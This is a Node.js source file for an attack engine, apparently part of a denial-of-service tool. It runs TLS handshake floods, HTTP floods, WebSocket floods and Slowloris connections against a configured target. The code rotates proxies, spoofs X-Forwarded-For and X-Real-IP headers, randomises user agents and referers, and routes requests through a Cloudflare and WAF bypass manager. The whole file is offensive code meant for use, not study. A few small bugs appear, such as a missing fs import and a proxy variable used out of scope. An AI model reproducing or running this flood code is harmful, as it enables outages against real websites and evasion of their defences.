// attack-engine.js
/**
 * Advanced TLS, HTTP, and WebSocket Flood Engine
 */

const tls = require('tls');
const net = require('net');
const http = require('http');
const https = require('https');
const WebSocket = require('ws');
const crypto = require('crypto');
const { URL } = require('url');
const zlib = require('zlib');
const { promisify } = require('util');

const gzip = promisify(zlib.gzip);
const deflate = promisify(zlib.deflate);

class AttackEngine {
    constructor(config, proxyManager, bypassManager) {
        this.config = config;
        this.proxyManager = proxyManager;
        this.bypassManager = bypassManager;
        
        this.stats = {
            requestsSent: 0,
            requestsSuccessful: 0,
            requestsFailed: 0,
            bytesSent: 0,
            bytesReceived: 0,
            startTime: 0,
            lastUpdate: 0
        };
        
        this.attackers = new Set();
        this.isRunning = false;
        this.userAgents = [];
        this.referers = [];
        
        this.loadResources();
    }
    
    async loadResources() {
        // Load user agents
        try {
            const data = await fs.readFile('user-agents.txt', 'utf8');
            this.userAgents = data.split('\n').filter(line => line.trim());
        } catch {
            this.userAgents = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1'
            ];
        }
        
        // Load referers
        try {
            const data = await fs.readFile('referers.txt', 'utf8');
            this.referers = data.split('\n').filter(line => line.trim());
        } catch {
            this.referers = [
                'https://www.google.com/',
                'https://www.facebook.com/',
                'https://twitter.com/',
                'https://www.reddit.com/',
                'https://www.youtube.com/',
                'https://www.amazon.com/'
            ];
        }
    }
    
    async startAttack() {
        if (this.isRunning) {
            console.warn('[!] Attack already running');
            return;
        }
        
        console.log('[+] Starting attack engine...');
        this.isRunning = true;
        this.stats.startTime = Date.now();
        this.stats.lastUpdate = Date.now();
        
        // Start statistics monitor
        this.statsInterval = setInterval(() => this.printStats(), 5000);
        
        // Start attack based on configuration
        const attackPromises = [];
        
        if (this.config.attack.enableTLSFlood) {
            attackPromises.push(this.startTLSFlood());
        }
        
        if (this.config.attack.enableHTTPFlood) {
            attackPromises.push(this.startHTTPFlood());
        }
        
        if (this.config.attack.enableWebSocketFlood) {
            attackPromises.push(this.startWebSocketFlood());
        }
        
        if (this.config.attack.enableSlowloris) {
            attackPromises.push(this.startSlowlorisAttack());
        }
        
        // Wait for attack duration or stop signal
        setTimeout(() => {
            this.stopAttack();
        }, this.config.attack.duration * 1000);
        
        // Start attack threads
        for (let i = 0; i < this.config.attack.threads; i++) {
            attackPromises.push(this.attackThread(i));
        }
        
        // Wait for all promises
        await Promise.allSettled(attackPromises);
    }
    
    async attackThread(threadId) {
        console.log(`[+] Starting attack thread ${threadId + 1}`);
        
        while (this.isRunning) {
            try {
                // Randomly choose attack method
                const methods = [];
                if (this.config.attack.enableTLSFlood) methods.push('tls');
                if (this.config.attack.enableHTTPFlood) methods.push('http');
                
                if (methods.length === 0) {
                    await new Promise(resolve => setTimeout(resolve, 1000));
                    continue;
                }
                
                const method = methods[Math.floor(Math.random() * methods.length)];
                
                switch (method) {
                    case 'tls':
                        await this.performTLSHandshake();
                        break;
                    case 'http':
                        await this.performHTTPRequest();
                        break;
                }
                
                // Rate limiting
                const delay = 1000 / this.config.attack.requestsPerSecond;
                await new Promise(resolve => setTimeout(resolve, delay));
                
            } catch (error) {
                this.stats.requestsFailed++;
                console.error(`[-] Thread ${threadId} error: ${error.message}`);
                
                // Exponential backoff on error
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
        }
        
        console.log(`[+] Attack thread ${threadId + 1} stopped`);
    }
    
    async performTLSHandshake() {
        return new Promise((resolve, reject) => {
            const options = {
                host: this.config.target.hostname,
                port: this.config.target.ssl ? (this.config.target.port || 443) : 443,
                servername: this.config.target.hostname,
                rejectUnauthorized: false,
                ciphers: [
                    'TLS_AES_256_GCM_SHA384',
                    'TLS_CHACHA20_POLY1305_SHA256',
                    'TLS_AES_128_GCM_SHA256',
                    'ECDHE-RSA-AES256-GCM-SHA384',
                    'ECDHE-RSA-AES128-GCM-SHA256'
                ].join(':'),
                honorCipherOrder: true,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3'
            };
            
            const socket = tls.connect(options, () => {
                this.stats.requestsSent++;
                this.stats.requestsSuccessful++;
                this.stats.bytesSent += socket.bytesWritten;
                this.stats.bytesReceived += socket.bytesRead;
                
                // Send some data to keep connection alive
                const data = this.generateRandomData();
                socket.write(data);
                
                // Close connection after short delay
                setTimeout(() => {
                    socket.end();
                    resolve();
                }, 100);
            });
            
            socket.setTimeout(10000);
            
            socket.on('error', (error) => {
                this.stats.requestsSent++;
                this.stats.requestsFailed++;
                reject(error);
            });
            
            socket.on('timeout', () => {
                socket.destroy();
                this.stats.requestsSent++;
                this.stats.requestsFailed++;
                reject(new Error('TLS handshake timeout'));
            });
        });
    }
    
    async performHTTPRequest() {
        const url = new URL(this.config.target.url);
        const isHTTPS = url.protocol === 'https:';
        const port = url.port || (isHTTPS ? 443 : 80);
        
        // Generate request options
        const options = {
            hostname: url.hostname,
            port: port,
            path: url.pathname + url.search,
            method: this.config.target.method || 'GET',
            headers: this.generateHTTPHeaders()
        };
        
        // Add proxy if enabled
        let agent = null;
        if (this.config.proxy.enabled) {
            const proxy = this.proxyManager.getNextProxy();
            if (proxy) {
                agent = this.proxyManager.createAgent(proxy);
            }
        }
        
        if (agent) {
            options.agent = agent;
        }
        
        return new Promise((resolve, reject) => {
            const request = (isHTTPS ? https : http).request(options, (response) => {
                let data = '';
                
                response.on('data', (chunk) => {
                    data += chunk;
                    this.stats.bytesReceived += chunk.length;
                });
                
                response.on('end', () => {
                    this.stats.requestsSent++;
                    this.stats.requestsSuccessful++;
                    this.stats.bytesSent += request.getHeader('Content-Length') || 0;
                    
                    // Update proxy stats if used
                    if (agent && proxy) {
                        const responseTime = Date.now() - startTime;
                        this.proxyManager.updateStats(proxy, true, responseTime);
                    }
                    
                    resolve(data);
                });
            });
            
            const startTime = Date.now();
            
            request.on('error', (error) => {
                this.stats.requestsSent++;
                this.stats.requestsFailed++;
                
                // Update proxy stats if used
                if (agent && proxy) {
                    this.proxyManager.updateStats(proxy, false, 0);
                }
                
                reject(error);
            });
            
            request.setTimeout(this.config.attack.timeout);
            
            request.on('timeout', () => {
                request.destroy();
                this.stats.requestsSent++;
                this.stats.requestsFailed++;
                reject(new Error('Request timeout'));
            });
            
            // Add request body for POST/PUT methods
            if (['POST', 'PUT', 'PATCH'].includes(options.method)) {
                const body = this.generateRequestBody();
                request.write(body);
                this.stats.bytesSent += body.length;
            }
            
            request.end();
        });
    }
    
    async performHTTPRequestWithBypass() {
        if (!this.config.bypass.cloudflare && !this.config.bypass.waf) {
            return this.performHTTPRequest();
        }
        
        try {
            const startTime = Date.now();
            
            const result = await this.bypassManager.bypassCloudflare(this.config.target.url, {
                method: this.config.target.method,
                fingerprint: this.bypassManager.getRandomFingerprint(),
                timeout: this.config.attack.timeout
            });
            
            const responseTime = Date.now() - startTime;
            
            this.stats.requestsSent++;
            this.stats.requestsSuccessful++;
            this.stats.bytesSent += result.body.length;
            this.stats.bytesReceived += result.body.length;
            
            return result.body;
            
        } catch (error) {
            this.stats.requestsSent++;
            this.stats.requestsFailed++;
            throw error;
        }
    }
    
    async startTLSFlood() {
        console.log('[+] Starting TLS flood attack...');
        
        while (this.isRunning) {
            try {
                await this.performMassiveTLSHandshakes();
                await new Promise(resolve => setTimeout(resolve, 100));
            } catch (error) {
                console.error(`[-] TLS flood error: ${error.message}`);
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
        }
    }
    
    async performMassiveTLSHandshakes() {
        const handshakes = [];
        const batchSize = Math.min(100, this.config.attack.maxConnections / 10);
        
        for (let i = 0; i < batchSize; i++) {
            handshakes.push(this.performTLSHandshake().catch(() => {}));
        }
        
        await Promise.allSettled(handshakes);
    }
    
    async startHTTPFlood() {
        console.log('[+] Starting HTTP flood attack...');
        
        while (this.isRunning) {
            try {
                await this.performMassiveHTTPRequests();
                await new Promise(resolve => setTimeout(resolve, 50));
            } catch (error) {
                console.error(`[-] HTTP flood error: ${error.message}`);
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
        }
    }
    
    async performMassiveHTTPRequests() {
        const requests = [];
        const batchSize = Math.min(50, this.config.attack.maxConnections / 20);
        
        for (let i = 0; i < batchSize; i++) {
            if (this.config.bypass.cloudflare || this.config.bypass.waf) {
                requests.push(this.performHTTPRequestWithBypass().catch(() => {}));
            } else {
                requests.push(this.performHTTPRequest().catch(() => {}));
            }
        }
        
        await Promise.allSettled(requests);
    }
    
    async startWebSocketFlood() {
        console.log('[+] Starting WebSocket flood attack...');
        
        const connections = [];
        const maxConnections = Math.min(100, this.config.attack.maxConnections);
        
        while (this.isRunning && connections.length < maxConnections) {
            try {
                const wsUrl = this.config.target.url.replace(/^http/, 'ws');
                const ws = new WebSocket(wsUrl);
                
                ws.on('open', () => {
                    this.stats.requestsSent++;
                    this.stats.requestsSuccessful++;
                    
                    // Send periodic messages
                    const interval = setInterval(() => {
                        if (ws.readyState === WebSocket.OPEN) {
                            const message = JSON.stringify({
                                type: 'ping',
                                timestamp: Date.now(),
                                data: this.generateRandomData(100)
                            });
                            
                            ws.send(message);
                            this.stats.bytesSent += message.length;
                        } else {
                            clearInterval(interval);
                        }
                    }, 1000);
                    
                    connections.push({ ws, interval });
                });
                
                ws.on('message', (data) => {
                    this.stats.bytesReceived += data.length;
                });
                
                ws.on('error', () => {
                    this.stats.requestsFailed++;
                });
                
                ws.on('close', () => {
                    connections.splice(connections.indexOf(ws), 1);
                });
                
                // Rate limiting
                await new Promise(resolve => setTimeout(resolve, 100));
                
            } catch (error) {
                console.error(`[-] WebSocket connection error: ${error.message}`);
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
        }
        
        // Cleanup on stop
        this.cleanupWebSockets = () => {
            connections.forEach(({ ws, interval }) => {
                clearInterval(interval);
                ws.close();
            });
        };
    }
    
    async startSlowlorisAttack() {
        console.log('[+] Starting Slowloris attack...');
        
        const connections = [];
        const maxConnections = Math.min(500, this.config.attack.maxConnections);
        
        while (this.isRunning && connections.length < maxConnections) {
            try {
                const socket = await this.createSlowlorisConnection();
                if (socket) {
                    connections.push(socket);
                    this.stats.requestsSent++;
                }
                
                // Rate limiting
                await new Promise(resolve => setTimeout(resolve, 100));
                
            } catch (error) {
                console.error(`[-] Slowloris connection error: ${error.message}`);
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
        }
        
        // Keep connections alive
        while (this.isRunning) {
            for (const socket of connections) {
                try {
                    await this.sendSlowlorisData(socket);
                } catch {
                    // Connection lost, remove it
                    const index = connections.indexOf(socket);
                    if (index > -1) {
                        connections.splice(index, 1);
                        this.stats.requestsFailed++;
                    }
                }
            }
            
            await new Promise(resolve => setTimeout(resolve, 30000));
        }
        
        // Cleanup
        connections.forEach(socket => {
            try {
                socket.destroy();
            } catch {}
        });
    }
    
    async createSlowlorisConnection() {
        return new Promise((resolve, reject) => {
            const url = new URL(this.config.target.url);
            const socket = net.createConnection({
                host: url.hostname,
                port: url.port || 80
            });
            
            socket.setTimeout(30000);
            
            socket.on('connect', () => {
                // Send partial HTTP request
                const request = `GET ${url.pathname} HTTP/1.1\r\n`;
                socket.write(request);
                
                // Send headers slowly
                setTimeout(() => {
                    const headers = `Host: ${url.hostname}\r\n`;
                    socket.write(headers);
                    
                    setTimeout(() => {
                        const userAgent = `User-Agent: ${this.getRandomUserAgent()}\r\n`;
                        socket.write(userAgent);
                        resolve(socket);
                    }, 10000);
                }, 10000);
            });
            
            socket.on('error', reject);
            socket.on('timeout', () => {
                socket.destroy();
                reject(new Error('Connection timeout'));
            });
        });
    }
    
    async sendSlowlorisData(socket) {
        return new Promise((resolve, reject) => {
            // Send additional headers slowly
            const headers = [
                `X-${Math.random().toString(36).substring(7)}: ${Math.random().toString(36).substring(7)}\r\n`,
                `Accept: ${['text/html', 'application/xhtml+xml', 'application/xml'][Math.floor(Math.random() * 3)]}\r\n`,
                `Accept-Language: ${['en-US,en;q=0.9', 'fr,fr-FR;q=0.8', 'de,de-DE;q=0.7'][Math.floor(Math.random() * 3)]}\r\n`
            ];
            
            let index = 0;
            
            const sendNextHeader = () => {
                if (index < headers.length) {
                    socket.write(headers[index]);
                    index++;
                    setTimeout(sendNextHeader, Math.random() * 10000 + 5000);
                } else {
                    resolve();
                }
            };
            
            sendNextHeader();
            
            socket.on('error', reject);
        });
    }
    
    generateHTTPHeaders() {
        const headers = {
            'User-Agent': this.getRandomUserAgent(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'max-age=0'
        };
        
        if (this.config.attack.randomReferers && this.referers.length > 0) {
            headers['Referer'] = this.referers[Math.floor(Math.random() * this.referers.length)];
        }
        
        if (this.config.attack.enableCookies) {
            headers['Cookie'] = this.generateCookies();
        }
        
        // Add random headers for bypass
        if (this.config.bypass.enableHeaderRandomization) {
            headers['X-Forwarded-For'] = this.generateRandomIP();
            headers['X-Real-IP'] = this.generateRandomIP();
            headers['X-Request-ID'] = crypto.randomBytes(16).toString('hex');
            
            // Random additional headers
            const extraHeaders = [
                'X-CSRF-Token',
                'X-XSRF-Token',
                'X-Requested-With',
                'X-Correlation-ID'
            ];
            
            for (let i = 0; i < 2; i++) {
                const header = extraHeaders[Math.floor(Math.random() * extraHeaders.length)];
                headers[header] = crypto.randomBytes(8).toString('hex');
            }
        }
        
        return headers;
    }
    
    generateRequestBody() {
        const methods = {
            'json': () => JSON.stringify({
                username: this.generateRandomString(8),
                password: this.generateRandomString(12),
                email: `${this.generateRandomString(8)}@example.com`,
                timestamp: Date.now(),
                token: crypto.randomBytes(32).toString('hex')
            }),
            
            'form': () => {
                const params = new URLSearchParams();
                params.append('username', this.generateRandomString(8));
                params.append('password', this.generateRandomString(12));
                params.append('csrf_token', crypto.randomBytes(16).toString('hex'));
                params.append('action', 'submit');
                return params.toString();
            },
            
            'xml': () => `<?xml version="1.0" encoding="UTF-8"?>
<request>
    <user>${this.generateRandomString(8)}</user>
    <password>${this.generateRandomString(12)}</password>
    <timestamp>${Date.now()}</timestamp>
</request>`
        };
        
        const method = ['json', 'form', 'xml'][Math.floor(Math.random() * 3)];
        return methods[method]();
    }
    
    generateCookies() {
        const cookies = [];
        const cookieNames = ['sessionid', 'csrftoken', 'auth_token', 'user_id', 'preferences'];
        
        for (let i = 0; i < 3; i++) {
            const name = cookieNames[Math.floor(Math.random() * cookieNames.length)];
            const value = crypto.randomBytes(16).toString('hex');
            cookies.push(`${name}=${value}`);
        }
        
        return cookies.join('; ');
    }
    
    generateRandomData(size = 1024) {
        return crypto.randomBytes(size).toString('hex');
    }
    
    generateRandomString(length) {
        return crypto.randomBytes(Math.ceil(length / 2)).toString('hex').slice(0, length);
    }
    
    generateRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }
    
    getRandomUserAgent() {
        if (this.userAgents.length === 0) return 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
        return this.userAgents[Math.floor(Math.random() * this.userAgents.length)];
    }
    
    printStats() {
        const now = Date.now();
        const elapsed = (now - this.stats.startTime) / 1000;
        
        const requestsPerSecond = this.stats.requestsSent / elapsed;
        const successRate = this.stats.requestsSuccessful / this.stats.requestsSent || 0;
        
        console.log('\n' + '='.repeat(80));
        console.log('ATTACK STATISTICS');
        console.log('='.repeat(80));
        console.log(`Elapsed Time: ${elapsed.toFixed(1)}s`);
        console.log(`Requests Sent: ${this.stats.requestsSent.toLocaleString()}`);
        console.log(`Requests Successful: ${this.stats.requestsSuccessful.toLocaleString()}`);
        console.log(`Requests Failed: ${this.stats.requestsFailed.toLocaleString()}`);
        console.log(`Success Rate: ${(successRate * 100).toFixed(2)}%`);
        console.log(`Requests/Second: ${requestsPerSecond.toFixed(2)}`);
        console.log(`Bytes Sent: ${this.formatBytes(this.stats.bytesSent)}`);
        console.log(`Bytes Received: ${this.formatBytes(this.stats.bytesReceived)}`);
        console.log(`Threads Active: ${this.config.attack.threads}`);
        
        if (this.config.proxy.enabled) {
            const proxyStats = this.proxyManager.getStats();
            console.log(`Proxies: ${proxyStats.valid}/${proxyStats.total} valid`);
        }
        
        console.log('='.repeat(80));
    }
    
    formatBytes(bytes) {
        const sizes = ['B', 'KB', 'MB', 'GB'];
        if (bytes === 0) return '0 B';
        const i = Math.floor(Math.log(bytes) / Math.log(1024));
        return (bytes / Math.pow(1024, i)).toFixed(2) + ' ' + sizes[i];
    }
    
    stopAttack() {
        if (!this.isRunning) return;
        
        console.log('[+] Stopping attack engine...');
        this.isRunning = false;
        
        // Clear intervals
        if (this.statsInterval) {
            clearInterval(this.statsInterval);
        }
        
        // Cleanup WebSocket connections
        if (this.cleanupWebSockets) {
            this.cleanupWebSockets();
        }
        
        // Print final stats
        this.printStats();
        
        console.log('[+] Attack stopped');
    }
}

module.exports = AttackEngine;